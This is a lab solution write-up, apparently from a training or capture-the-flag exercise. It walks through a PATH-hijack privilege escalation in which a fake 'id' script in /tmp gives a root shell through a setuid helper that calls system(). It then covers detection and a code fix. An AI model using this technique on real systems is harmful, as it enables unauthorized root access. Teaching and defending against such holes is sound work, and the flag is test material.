# Lab 05 — Solution

> Spoilers. Try [guide.md](guide.md) first.

## Walkthrough

```bash
cd /tmp

# 1. Create a malicious "id" that launches a root shell, and make it executable
printf '#!/bin/bash\n/bin/bash\n' > id
chmod +x id

# 2. Put /tmp first in PATH and run the setuid helper. It calls "id" by relative
#    name, so OUR id runs - and because the helper already did setuid(0), the
#    shell keeps root.
PATH=/tmp:$PATH /opt/lab/05-path-hijack/statuscheck

# 3. You are now root
id        # uid=0(root)   (the real id, found once you fix PATH)
cat /opt/lab/05-path-hijack/flag.txt
# RUCR{relative_path_hijack_via_system}
```

## Why it works

The helper runs `system("id")`. `system()` invokes `/bin/sh -c "id"`, which
resolves `id` through `$PATH`. We placed `/tmp` first, so `/tmp/id` (our script)
runs. The helper called `setuid(0)` first, so the real UID is 0 and the shell
does not drop privileges — our script executes as root.

## Detection

- `auditd` on `execve` shows the setuid helper executing a program from `/tmp`.
- Process monitoring would show `statuscheck` spawning `/bin/bash` from an
  unusual working directory.

## Fix

Call commands by absolute path and reset `PATH` in privileged code:
```c
putenv("PATH=/usr/bin:/bin");
execl("/usr/bin/id", "id", (char*)NULL);
```
Or remove the setuid bit: `sudo chmod u-s /opt/lab/05-path-hijack/statuscheck`.
